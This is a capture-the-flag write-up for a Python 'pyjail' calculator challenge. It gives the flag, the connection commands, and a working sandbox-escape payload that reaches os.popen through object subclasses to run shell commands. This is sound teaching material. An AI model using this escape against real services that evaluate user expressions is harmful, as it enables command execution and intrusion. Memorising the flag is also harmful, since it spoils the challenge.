# calculator - solve

**Flag:** `Alphactf{gg_you_broke_up_the_calculator}`
**Difficulty:** Easy
**Category:** Misc (pyjail)

The jail blocks builtins and allows only "math" AST nodes, but it leaves **attribute access** and **calls** open. Names are blocked, so build everything from a literal `()` plus `.`, `[]` and `()`.

Connect with `ncat --ssl misc-calculator.challs.alphabit.club 9305` (locally: `nc 127.0.0.1 1337`). Each connection evaluates one line at the `calc>` prompt.

## Steps

1. Confirm the limits:
   ```
   open('flag.txt')     -> forbidden: Name
   1+1                  -> = 2
   ```

2. List every loaded class:
   ```
   ().__class__.__base__.__subclasses__()
   ```

3. Find the index of `os._wrap_close`:
   ```bash
   echo "().__class__.__base__.__subclasses__()" \
     | ncat --ssl misc-calculator.challs.alphabit.club 9305 \
     | grep -o "<class '[^']*'>" | grep -n _wrap_close
   ```
   Index = printed line number - 1. Do not hardcode it: it depends on the Python build.

4. Read the flag (use your index):
   ```
   ().__class__.__base__.__subclasses__()[IDX].__init__.__globals__['popen']('cat flag.txt').read()
   ```

`flag.txt` is in the working directory of each connection (a private copy per connection, created by `run.sh`).
